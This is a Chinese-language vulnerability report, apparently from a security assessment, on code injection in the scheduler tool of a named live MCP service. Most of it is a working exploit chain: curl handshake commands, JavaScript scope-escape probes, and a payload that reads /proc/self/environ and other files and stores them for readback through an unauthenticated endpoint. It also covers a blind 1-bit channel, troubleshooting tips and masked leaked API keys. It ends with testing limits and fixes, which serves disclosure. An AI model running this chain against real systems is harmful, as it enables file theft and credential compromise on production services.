# DZap ais.dzap.io MCP SheluderTool → 调度器 new Function 任意 JS 执行 → 全量文件外带

实例：https://ais.dzap.io（MCP Streamable HTTP，Cloudflare 前置；K_SERVICE=nlp-ai / NODE_ENV=staging / PORT=3001）
来源：task#233 / finding_id=3274（初验，表达式求值）→ 3345（升级：process 可达 + /etc/passwd 内容级读取）→ **3375（本条新增：写读同库放大器 + 12 文件 + 12 个第三方密钥）**，均 verified / confirmed
等级：**critical**

## 0. 同族条目
- `/mcp` 零鉴权与 21 个工具枚举面：`dzap-ais-mcp-zeroauth-full-tool-surface`
- `GET /schedules/:userId` 跨用户读调度记录 IDOR：`dzap-ais-schedules-userid-zeroauth-idor`
- 本条：写入侧 `condition` 进入 `new Function` 源码位置（code injection sink）+ 用调度表当文件外带通道

## 1. 前置条件（三条）
- 零账号 / 零 Cookie / 零 Authorization / 零 api-key；只需 `initialize` 无条件签发的 `mcp-session-id`
  （`DZAP_MCP_HTTP_TOKEN` 未配置，已从 `/proc/self/environ` 反证该键不存在）
- `curl -sk --noproxy '*'` 直连（走平台 mitm 会改写 SSE 或 000 = 假阴性）；
  `Accept` 必须**同时**含 `application/json` 与 `text/event-stream`
- 自建 userId，**不得复用他人 userId**；`timeTrigger` 设为已过期时刻（now-45s）以便下一轮 60s 调度立即命中
- 线上无删除接口：测完记录会留在目标库，统一用不存在代币 + `amount=0`，并登记遗留条数

## 2. 三步握手

```bash
# ① initialize → 取响应头 mcp-session-id（Cloud Run 另发 GAESA 亲和 cookie，务必同时保存）
curl -sk --noproxy '*' -m 30 https://<mcp-host>/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  --data '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}'

# ② notifications/initialized → 202（空体）
curl -sk --noproxy '*' https://<mcp-host>/mcp \
  -H 'Content-Type: application/json' -H "Mcp-Session-Id: $SID" \
  --data '{"jsonrpc":"2.0","method":"notifications/initialized"}'

# ③ tools/call SheluderTool（见下）
```

## 3. 证伪门（先证明 condition 真被求值）
同一 `timeTrigger`、同一 userId 写三条，只改 condition：

| canary | condition | 期望 | 实测 |
|---|---|---|---|
| P1_GFALSE | `1>=2` | pending，`updated_at` 不变 | ✅ pending |
| P1_GTRUE | `1>=0` | done，`updated_at` 被改写 | ✅ done |
| P1_GNONE | 无 onChainTrigger | done | ✅ done |

若不求值 condition，`1>=2` 也会 done —— 实测停在 pending ⇒ **求值真实发生**。
过了这道门，`done/pending` 才可以当 1-bit 读数用。

## 4. 逃逸链

```js
// 作用域探针（3/3 done=true）—— with(context) 只叠加对象环境，不阻断全局作用域
(()=>{try{return typeof process !== "undefined"}catch(e){return false}})()
(()=>{try{return this.constructor.constructor("return typeof process")() === "object"}catch(e){return false}})()
(()=>{try{return typeof fetch === "function"}catch(e){return false}})()

// 文件读判据
process.version.startsWith("v")                                            // done（真 Node process）
process.mainModule.require("fs").readFileSync("/etc/hostname").length > 0  // done（require 可调、fs 可载）
typeof process.pid === "number"                                            // done
```

### 内容级证明（排除「常量/mock」）
```
/etc/passwd  首字符 charCodeAt(0) === 114      → done   ✅ 'r'
/etc/passwd  首字符 >=97 && <=122              → done   ✅
/etc/hostname 位切片（6 位）+ >=48/<58         → 低 6 位 = 0b100101 且 <58
```
两个不同路径读出不同首字符，且 `/etc/passwd` 精确命中规范值 114('r') ⇒ **真实任意文件读**。

## 5. ★放大器：写库 + 读库同一副本，一次写入换回整份文件

这是本条（finding 3375）相对前两轮的核心升级 —— 不需要逐位盲外带，直接**把文件塞进调度表再整份读回**。

```js
// condition 模板（核心：借服务端已加载的模块句柄拿到 insertSchedule，无需猜 schema）
(()=>{try{
  var K="ENV", PS=["/proc/self/environ"];
  var fs = process.mainModule.require("fs"), o = {k:K};
  for (var i=0;i<PS.length;i++){
    try{ o.b64 = fs.readFileSync(PS[i]).toString("base64"); o.p = PS[i]; o.n = o.b64.length; break }
    catch(e){ o.errs=(o.errs||[]).concat(PS[i]+" => "+String(e.code||"")+": "+String(e.message||e).slice(0,140)) }
  }
  // 在 require.cache 里找含 insertSchedule 的模块导出
  var M = process.mainModule, C = M.require.cache||{}, ex = null, k;
  for (k in C){ try{ var e2 = C[k] && C[k].exports;
    if (e2 && typeof e2.insertSchedule === "function"){ ex = e2; break } }catch(e){} }
  var now = new Date().toISOString();
  var r = { id:"probe-"+Date.now(), userId:"<自建userId>", chain:"X", action:"zap",
            data: JSON.stringify(o), timeTrigger:"2099-01-01T00:00:00Z",
            onChainTrigger:null, status:"done", createdAt:now, updatedAt:now };
  if (ex){ try{ ex.insertSchedule(r); return true }catch(e){} }
  return false
}catch(e){return false}})()
```

```bash
# 写入（tools/call）；响应 result.content[0].text 里能看到新 schedule 的 JSON（status: pending）
curl -sk --noproxy '*' https://<mcp-host>/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' -H "Mcp-Session-Id: $SID" \
  --data '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"SheluderTool","arguments":{
    "userId":"<自建userId>","chain":"Ethereum","action":"buy",
    "data":"{\"k\":\"ENV\",\"n\":0}",
    "timeTrigger":"<now-45s ISO8601Z>",
    "onChainTrigger":{"contract":"0x000000000000000000000000000000000000dEaD",
      "event":"Transfer","condition":"<上面的 condition>"}}}}'

# ≥60s 后读回：★写读同库同副本，一条 condition 换回整份文件
curl -sk --noproxy '*' "https://<mcp-host>/schedules/<自建userId>" -H 'Accept: application/json'
# 返回 JSON 数组；data 字段即 {"k":"ENV","p":"/proc/self/environ","b64":"<base64>","n":1548}
# base64 解码 = environ 全文（1548 字节）
```

**判据**：`n` = 实际字节数，且 base64 解码后内容自洽（例如 environ 里含 `K_SERVICE=`）。
**为什么要先读 db.js**：一次读出 `/app/dist/src/Sheluder/db.js`（2993B）即证表结构（`schedules` 全 10 列 +
`insertSchedule/getDueSchedules/updateScheduleStatus/getAllSchedules/getScheduleByUserId` 五个函数），
说明写库与读回在同一 DB 同一副本、放大器不依赖猜 schema。

### 实测外带清单（12 个文件，4 轮共 27 发）
| key | path | bytes | 备注 |
|---|---|---|---|
| ENV | /proc/self/environ | 1548 | ★密钥面 |
| CMD | /proc/self/cmdline | 30 | |
| HOSTS | /etc/hosts | 145 | 含 169.254.169.254 metadata.google.internal |
| RESOLV | /etc/resolv.conf | 51 | nameserver 169.254.169.254 |
| TCP | /proc/net/tcp | 150 | 仅表头（无连接） |
| ROUTE | /proc/net/route | 384 | eth1 默认路由 + eth2 169.254.169.232/25 元数据链路 |
| PKG | /app/package.json | 2049 | docker 目标镜像 gcr.io/<org>/nlp-ai |
| SDKDEF | /app/dist/src/sdk 默认导出片段 | 192 | |
| SRV | /app/dist/src/server/index.js | 1490 | 含 startSchedulerLoop(60*1000) 与 DZAP_STARTUP_PASSWORD 用法 |
| DBJS | /app/dist/src/Sheluder/db.js | 2993 | 表结构与五个函数 |
| DOTENV | /app/.env | ENOENT | 阴性 |
| CFG1 | /app/dist/src/config/index.js 与 config.js | ENOENT | 阴性 |

### 泄露面（只登记掩码，不验活、不取明文）
`/proc/self/environ` 内 12 个真实第三方生产密钥（形如 `OPENAI_API_KEY=sk-pro****`、
`ANTHROPIC_API_KEY=sk-ant****`、`GEMINI_API_KEY=AIza****`、`NPM_TOKEN=ghp_****`、
`SLACK_BOT_TOKEN=xoxb-****`、`SLACK_SIGNING_SECRET=****`、`MORALIS_API_KEY=eyJ****` 等），
另有 `DZAP_STARTUP_PASSWORD`（`server/index.js:18` 用于 `defaultSdk.initialize`）。

## 6. 1-bit 匿名盲外带通道（备选，放大器不可用时）

`status` 只有 pending / done 两态（true → running → done；false → 留 pending），因此任意布尔表达式即回传 1 bit：

```bash
# 写入：condition 为布尔表达式
# 回读：curl -sk --noproxy '*' "https://<mcp-host>/schedules/<userId>" | grep -o '"status":"[a-z]*"'
```
注意：每 bit 一条记录，产出率极低（一条/60s），只在前述 insertSchedule 放大器不可用时用。

## 7. 机理

`dist/src/Sheluder/scheduler.js`（0.0.1 / 0.0.2 逐字一致）：
```js
new Function("context", "with(context) { return " + condition + "; }")
```
`condition` 源自零鉴权 `POST /mcp` 的 `SheluderTool.onChainTrigger.condition`
（zod schema 仅约束为 string，`additionalProperties:false` 不限制内容）；
true → `updateScheduleStatus("running")→("done")`，false → 留 pending。
1.0.0 有正则白名单（用首字符为数字的 `1>=0` 证明走的是 0.0.x 拼接语义）。

## 8. 失败排查

| 现象 | 原因 |
|---|---|
| 000 / TLS EOF / 空响应 | 没加 `--noproxy '*'` |
| 400 且无 mcp-session-id | `Accept` 缺 `text/event-stream`，或没先 initialize |
| tools/call 参数报错 | `onChainTrigger` 三字段全 required，`additionalProperties:false` |
| 一直 pending | timeTrigger 未到；或 condition 语法错（被 catch 成 false） |
| 写入成功但读回没有那条 | 调度周期未到（60s）；或 insertSchedule 未在 require.cache 命中（回 false 时 status 仍 done 但 data 不落） |
| 410099 / 设备已登出 | 打到了别的 handler（如 member 系），不是本 sink |

## 9. 纪律与边界（必须遵守）

- 只用**自己的** userId；不触碰他人调度记录；不 UPDATE/DELETE 任何人记录
- condition 用纯 JS 表达式/IIFE；**不用** `fetch`/`XMLHttpRequest`/`child_process`；
  无出站、无元数据请求（不访问 169.254.169.254）、无写文件、无破坏性副作用
- 单目标 ≤40 发、≤2 req/s，无 429
- 线上无删除接口 ⇒ 遗留 canary 只能登记（本条实验共 27 发，全部落在自建 userId 下）
- 凭据只留掩码，不验活、不取明文

## 10. 修复

- `condition` 不要用字符串拼 `new Function`；改为受限 DSL 或白名单解析器（如只允许 `identifier op number`）
- 禁止 `with`；收紧解析上限与长度
- `/mcp` 的 tools/call 需要鉴权与 userId 归属校验；不要无条件签发 session
- 调度器的 DB 模块不应作为可被 JS 上下文反射到的全局句柄（隔离 scheduler 的模块作用域）